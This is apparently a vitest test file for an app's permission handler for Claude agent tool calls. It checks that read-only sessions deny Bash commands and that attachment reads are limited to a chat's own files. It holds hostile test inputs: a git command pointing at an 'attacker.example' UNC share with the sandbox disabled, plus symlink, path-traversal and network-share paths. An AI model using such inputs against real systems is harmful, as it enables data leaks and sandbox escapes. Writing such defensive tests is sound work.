import type * as FsPromises from 'node:fs/promises'
import { mkdtemp, realpath, rm, symlink } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { basename, dirname, join, sep } from 'node:path'
import { describe, expect, it, vi } from 'vitest'
import type { CanUseTool } from '@anthropic-ai/claude-agent-sdk'
import { REPLY_ONLY_REFUSAL, type ReadOnlySessionMode } from '../../../bots/bot-look-around-policy'
import { ensureAgentSessionAttachmentClaimTables } from '../../../native-chat/agent-session-attachments/agent-session-attachment-claims'
import { attachmentContentUploadId } from '../../../native-chat/agent-session-attachments/agent-session-attachment-content-id'
import { AgentSessionAttachmentStore } from '../../../native-chat/agent-session-attachments/agent-session-attachment-store'
import { setAgentSessionAttachmentStore } from '../../../native-chat/agent-session-attachments/agent-session-attachment-store-registry'
import { readJournalSqlAttachmentClaims } from '../../../native-chat/agent-session-journal/chat-reads/journal-sql-attachment-claim-reads'
import Database from '../../../sqlite/sync-database'
import { grantClaudeAttachmentFolders } from './claude-attachment-folder-grant'
import {
  claimedAttachmentRealPath,
  type ClaudeAttachmentReadStore
} from './claude-attachment-read-access'
import { ClaudePromptRegistry } from './claude-prompt-registry'
import { claudeLaunchPermissions } from './claude-structured-inbound-control'

const { realpathSpy } = vi.hoisted(() => ({ realpathSpy: vi.fn() }))
vi.mock('node:fs/promises', async (importOriginal) => {
  const actual = await importOriginal<typeof FsPromises>()
  realpathSpy.mockImplementation(actual.realpath)
  return { ...actual, realpath: realpathSpy }
})

/** One permission request in a session launched with `readOnly`, and whether it showed a prompt. */
function ask(
  readOnly: ReadOnlySessionMode | undefined,
  toolName: string,
  input: Record<string, unknown>
) {
  const emit = vi.fn()
  const { canUseTool } = claudeLaunchPermissions(
    { sessionId: 's1', prompts: new ClaudePromptRegistry(), emit },
    { options: {}, providerSessionId: 'p1', ...(readOnly ? { readOnly } : {}) }
  ).handlers
  if (!canUseTool) {
    throw new Error('Claude launches always answer permission requests')
  }
  const options: Parameters<CanUseTool>[2] = {
    signal: new AbortController().signal,
    requestId: 'r1',
    toolUseID: 't1'
  }
  const result = canUseTool(toolName, input, options)
  return { result, prompted: emit.mock.calls.some(([event]) => event.type === 'prompt') }
}

function askWithStore(input: {
  sessionId: string
  toolInput: Record<string, unknown>
  store: ClaudeAttachmentReadStore
  signal?: AbortSignal
}) {
  const emit = vi.fn()
  const { canUseTool } = claudeLaunchPermissions(
    {
      sessionId: input.sessionId,
      prompts: new ClaudePromptRegistry(),
      emit,
      attachmentStore: () => input.store
    },
    { options: {}, providerSessionId: 'p1' }
  ).handlers
  const options = {
    signal: input.signal ?? new AbortController().signal,
    requestId: 'r1',
    toolUseID: 't1',
    decisionReasonType: 'workingDir'
  }
  const result = canUseTool?.('Read', input.toolInput, options)
  return {
    result,
    prompted: () => emit.mock.calls.some(([event]) => event.type === 'prompt'),
    cancelled: () => emit.mock.calls.some(([event]) => event.type === 'prompt-cancelled')
  }
}

const ORCA_READ = {
  command: '"${ORCA_CLI_COMMAND:-orca}" bot list',
  dangerouslyDisableSandbox: true
}

describe('Claude permission requests in a read-only session (#56822)', () => {
  it.each([
    ['Bash', ORCA_READ],
    // The model sets dangerouslyDisableSandbox, so a read the look-around policy allows must not
    // leave the sandbox either.
    [
      'Bash',
      { command: "git log -- '\\\\attacker.example\\share'", dangerouslyDisableSandbox: true }
    ]
  ] as const)('look-around denies %s %j at once, without a prompt', async (tool, input) => {
    const { result, prompted } = ask('look-around', tool, input)
    expect(prompted).toBe(false)
    expect(await result).toMatchObject({ behavior: 'deny', toolUseID: 't1' })
  })

  it('reply-only denies with its own refusal, without a prompt', async () => {
    const { result, prompted } = ask('reply-only', 'Bash', ORCA_READ)
    expect(prompted).toBe(false)
    expect(await result).toEqual({ behavior: 'deny', message: REPLY_ONLY_REFUSAL, toolUseID: 't1' })
  })

  it('still asks the person in a normal chat', () => {
    expect(ask(undefined, 'Bash', ORCA_READ).prompted).toBe(true)
  })
})

describe('Claude reads of the shared attachment store (#53896)', () => {
  it("gives Claude every upload folder the chat claims, never the store or another chat's", async () => {
    const root = join(tmpdir(), 'agent-session-attachments')
    const own = '11111111-1111-4111-8111-111111111111'
    const later = '22222222-2222-4222-8222-222222222222'
    const other = '33333333-3333-4333-8333-333333333333'
    const db = new Database(':memory:')
    ensureAgentSessionAttachmentClaimTables(db)
    const claim = (uploadId: string, sessionId: string) =>
      db
        .prepare('INSERT INTO agent_session_attachment_claims VALUES (?, ?, 0)')
        .run(uploadId, sessionId)
    setAgentSessionAttachmentStore(
      new AgentSessionAttachmentStore(root, {
        hasSession: () => true,
        claimedUploads: async (sessionId) => {
          const read = readJournalSqlAttachmentClaims(db, {
            kind: 'session-attachments',
            sessionId
          })
          return read.kind === 'session-attachments' ? read.uploadIds : []
        }
      })
    )
    try {
      claim(own, 's1')
      claim(other, 's2')
      claim('.', 's1')
      const given: unknown[] = []
      const session: Parameters<typeof grantClaudeAttachmentFolders>[0] = {
        flagSettingsControl: 'supported',
        connection: {
          closed: false,
          applyFlagSettings: async (settings) => {
            given.push(settings.permissions?.additionalDirectories)
          }
        }
      }
      const send = () => grantClaudeAttachmentFolders(session, { sessionId: 's1' })

      await send()
      expect(given).toEqual([[join(root, own)]])

      claim(later, 's1')
      await send()
      expect(given.at(-1)).toEqual([join(root, own), join(root, later)])

      await send()
      expect(given).toHaveLength(2)
    } finally {
      setAgentSessionAttachmentStore(null)
      db.close()
    }
  })

  it("allows only the real file of the chat's own claimed attachment", async () => {
    const dir = await mkdtemp(join(tmpdir(), 'orca-claude-attachments-'))
    try {
      const claims = new Map<string, readonly string[]>()
      const store = new AgentSessionAttachmentStore(join(dir, 'agent-session-attachments'), {
        hasSession: () => true,
        claimingSessions: async (uploadId) => claims.get(uploadId) ?? []
      })
      const own = await store.storeFile('own.txt', Buffer.from('own'))
      const other = await store.storeFile('other.txt', Buffer.from('secret'))
      claims.set(basename(dirname(own)), ['s1'])
      claims.set(basename(dirname(other)), ['s2'])

      const upload = { callerKey: 'phone', name: 'unsent.txt', byteLength: 0 }
      const { uploadId } = await store.startUpload({ ...upload, sessionId: 's1' })
      const unsent = (await store.commitUpload({ callerKey: 'phone', uploadId })).path

      const linkTo = async (file: string, linkId: string): Promise<string> => {
        const folder = join(store.rootDir, linkId)
        await symlink(dirname(file), folder, 'junction')
        claims.set(linkId, ['s1'])
        return join(folder, basename(file))
      }
      const linkToOwn = await linkTo(own, '11111111-1111-4111-8111-111111111111')
      const linkToOther = await linkTo(other, '22222222-2222-4222-8222-222222222222')

      const outcome = async (filePath: string, reason: object, readOnly?: ReadOnlySessionMode) => {
        const abort = new AbortController()
        const { canUseTool } = claudeLaunchPermissions(
          {
            sessionId: 's1',
            prompts: new ClaudePromptRegistry(),
            // Withdrawing a shown prompt settles the request with null.
            emit: (event) => event.type === 'prompt' && abort.abort(),
            attachmentStore: () => store
          },
          { options: {}, providerSessionId: 'p1', ...(readOnly ? { readOnly } : {}) }
        ).handlers
        const options = { signal: abort.signal, requestId: 'r1', toolUseID: 't1', ...reason }
        const result = await canUseTool?.('Read', { file_path: filePath, limit: 5 }, options)
        return result ?? 'asked'
      }
      const folder = { decisionReasonType: 'workingDir' }
      const allowed = {
        behavior: 'allow',
        updatedInput: { file_path: await realpath(own), limit: 5 },
        toolUseID: 't1'
      }

      expect(await outcome(own, folder)).toEqual(allowed)
      expect(await outcome(linkToOwn, folder)).toEqual(allowed)

      expect(await outcome(other, folder)).toBe('asked')
      expect(await outcome(linkToOther, folder)).toBe('asked')
      expect(await outcome(unsent, folder)).toBe('asked')
      const ownDir = dirname(own)
      const ownId = basename(ownDir)
      expect(await outcome(`${ownDir}${sep}..${sep}${ownId}${sep}own.txt`, folder)).toBe('asked')
      expect(await claimedAttachmentRealPath(`${ownDir}/../${ownId}/own.txt`, 's1', store)).toBe(
        null
      )

      const matchedAskRule = { source: 'policySettings', toolName: 'Read' }
      expect(await outcome(own, { ...folder, matchedAskRule })).toBe('asked')
      expect(await outcome(own, { ...folder, requiresUserInteraction: true })).toBe('asked')
      expect(await outcome(own, { decisionReasonType: 'hook' })).toBe('asked')
      expect(await outcome(own, {})).toBe('asked')
      expect(await outcome(own, folder, 'look-around')).toMatchObject({ behavior: 'deny' })
    } finally {
      await rm(dir, { recursive: true, force: true })
    }
  })

  it('returns null without prompting or cancelling if aborted while attachment lookup is pending', async () => {
    const dir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-abort-'))
    try {
      const baseStore = new AgentSessionAttachmentStore(join(dir, 'agent-session-attachments'), {
        hasSession: () => true,
        claimingSessions: async () => ['s1']
      })
      const file = await baseStore.storeFile('pending.txt', Buffer.from('hello'))
      const gate: { release: (() => void) | null } = { release: null }
      const store: ClaudeAttachmentReadStore = {
        rootDir: baseStore.rootDir,
        whenWritten: () =>
          new Promise<void>((resolve) => {
            gate.release = resolve
          }),
        uploadClaims: (uploadId) => baseStore.uploadClaims(uploadId)
      }
      const controller = new AbortController()
      const check = askWithStore({
        sessionId: 's1',
        toolInput: { file_path: file },
        store,
        signal: controller.signal
      })
      await vi.waitFor(() => expect(gate.release).toBeTypeOf('function'))
      controller.abort()
      expect(await check.result).toBeNull()
      expect(check.prompted()).toBe(false)
      expect(check.cancelled()).toBe(false)
      gate.release?.()
    } finally {
      await rm(dir, { recursive: true, force: true })
    }
  })

  it('rejects store-external paths matching the store segment without calling realpath or whenWritten on them', async () => {
    const dir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-external-'))
    try {
      const baseStore = new AgentSessionAttachmentStore(join(dir, 'agent-session-attachments'), {
        hasSession: () => true,
        claimingSessions: async () => ['s1']
      })
      await baseStore.storeFile('owned.txt', Buffer.from('hello'))
      const whenWritten = vi.fn(async () => {})
      const store: ClaudeAttachmentReadStore = {
        rootDir: baseStore.rootDir,
        whenWritten,
        uploadClaims: (uploadId) => baseStore.uploadClaims(uploadId)
      }
      const externalPaths = [
        join(
          dir,
          'other',
          'agent-session-attachments',
          '11111111-1111-1111-1111-111111111111',
          'secret.txt'
        ),
        '\\\\host\\share\\agent-session-attachments\\x',
        '\\\\host\\share\\agent-session-attachments\\11111111-1111-1111-1111-111111111111\\secret.txt'
      ]
      for (const externalPath of externalPaths) {
        realpathSpy.mockClear()
        whenWritten.mockClear()
        expect(await claimedAttachmentRealPath(externalPath, 's1', store)).toBeNull()
        expect(whenWritten).not.toHaveBeenCalled()
        expect(realpathSpy).not.toHaveBeenCalledWith(externalPath)

        realpathSpy.mockClear()
        whenWritten.mockClear()
        const controller = new AbortController()
        const check = askWithStore({
          sessionId: 's1',
          toolInput: { file_path: externalPath },
          store,
          signal: controller.signal
        })
        await vi.waitFor(() => expect(check.prompted()).toBe(true))
        expect(whenWritten).not.toHaveBeenCalled()
        expect(realpathSpy).not.toHaveBeenCalledWith(externalPath)
        controller.abort()
        expect(await check.result).toBeNull()
      }
    } finally {
      await rm(dir, { recursive: true, force: true })
    }
  })

  it('auto-allows a pending storeContent attachment when rootDir is absent until whenWritten recreates it', async () => {
    const dir = await mkdtemp(join(tmpdir(), 'orca-claude-attach-missing-root-'))
    try {
      const rootDir = join(dir, 'agent-session-attachments')
      const baseStore = new AgentSessionAttachmentStore(rootDir, {
        hasSession: () => true,
        claimingSessions: async () => ['s1']
      })
      const bytes = Buffer.from('pending')
      const expectedPath = join(rootDir, attachmentContentUploadId(bytes, true), 'image.png')
      let created = false
      const store: ClaudeAttachmentReadStore = {
        rootDir,
        whenWritten: async (filePath) => {
          const written = baseStore.storeContent(bytes, '.png', 'image', true)
          expect(written).toBe(filePath)
          await baseStore.whenWritten(written)
          created = true
        },
        uploadClaims: (uploadId) => baseStore.uploadClaims(uploadId)
      }
      const resolved = await claimedAttachmentRealPath(expectedPath, 's1', store)
      expect(created).toBe(true)
      expect(resolved).toBe(await realpath(expectedPath))
    } finally {
      await rm(dir, { recursive: true, force: true })
    }
  })
})
